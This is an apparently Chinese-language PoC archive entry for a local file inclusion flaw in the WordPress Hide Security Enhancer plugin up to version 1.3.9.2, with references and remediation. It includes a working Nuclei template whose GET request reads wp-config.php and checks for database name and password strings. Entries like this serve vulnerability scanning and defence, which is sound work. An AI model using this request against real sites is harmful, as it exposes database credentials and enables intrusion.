---
title: 'hide-security-enhancer-lfi: WordPress Hide Security Enhancer 1.3.9.2 Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Hide Security Enhancer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/hide-security-enhancer-lfi.yaml
biupoc_url: https://poc.biu.life/ti/CX9nSBpEPFn4SCgF2_eMdoNLcXiLzAwLq4941RsEqxI_pau5reIJNeBEW80SqSAdcg7HDSFMMtEo2DR5gFvrrPlnS_by_hK5kM2gxp14n1f9LRxzfYmHhl0Rhn8QGK3fkS-OiM93
references:
- https://secupress.me/blog/arbitrary-file-download-vulnerability-in-wp-hide-security-enhancer-1-3-9-2/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-hide-security-enhancer/wp-hide-security-enhancer-1392-arbitrary-file-download
- https://patchstack.com/database/wordpress/plugin/wp-hide-security-enhancer/vulnerability/wordpress-wp-hide-security-enhancer-plugin-1-3-9-2-arbitrary-file-download-vulnerability
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wp-hide-security-enhancer-arbitrary-file-download-1-3-9-2/
- https://wpscan.com/plugin/wp-hide-security-enhancer/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/hide-security-enhancer-lfi.yaml
---

# hide-security-enhancer-lfi: WordPress Hide Security Enhancer 1.3.9.2 Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CX9nSBpEPFn4SCgF2_eMdoNLcXiLzAwLq4941RsEqxI_pau5reIJNeBEW80SqSAdcg7HDSFMMtEo2DR5gFvrrPlnS_by_hK5kM2gxp14n1f9LRxzfYmHhl0Rhn8QGK3fkS-OiM93) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Hide Security Enhancer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Hide Security Enhancer version 1.3.9.2 or less is susceptible to a local file inclusion vulnerability which could allow malicious visitors to download any file in the installation.

## PoC

```yaml
id: hide-security-enhancer-lfi

info:
  name: WordPress Hide Security Enhancer 1.3.9.2 Local File Inclusion
  author: dhiyaneshDK
  severity: high
  description: WordPress Hide Security Enhancer version 1.3.9.2 or less is susceptible to a local file inclusion vulnerability which could allow malicious visitors to download any file in the installation.
  remediation: Upgrade to version 1.4 or later.
  reference:
    - https://secupress.me/blog/arbitrary-file-download-vulnerability-in-wp-hide-security-enhancer-1-3-9-2/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,lfi,wp,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/wp-hide-security-enhancer/router/file-process.php?action=style-clean&file_path=/wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022044313fe48aee3b4d0bd1189cf9281bab8aa25eb1c56fe42866e1ab36e9736188022100b555e9725d79f1fbf27ff598029526046ce460f569208e81f06f7338301ed0d2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hide-security-enhancer-lfi-wordpress-hide-security-enhancer-1-3-9-2-local-file-inclusion.yaml`](../../pocs/2025/2025_hide-security-enhancer-lfi-wordpress-hide-security-enhancer-1-3-9-2-local-file-inclusion.yaml)


## 参考链接

- https://secupress.me/blog/arbitrary-file-download-vulnerability-in-wp-hide-security-enhancer-1-3-9-2/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-hide-security-enhancer/wp-hide-security-enhancer-1392-arbitrary-file-download
- https://patchstack.com/database/wordpress/plugin/wp-hide-security-enhancer/vulnerability/wordpress-wp-hide-security-enhancer-plugin-1-3-9-2-arbitrary-file-download-vulnerability
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wp-hide-security-enhancer-arbitrary-file-download-1-3-9-2/
- https://wpscan.com/plugin/wp-hide-security-enhancer/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/hide-security-enhancer-lfi.yaml
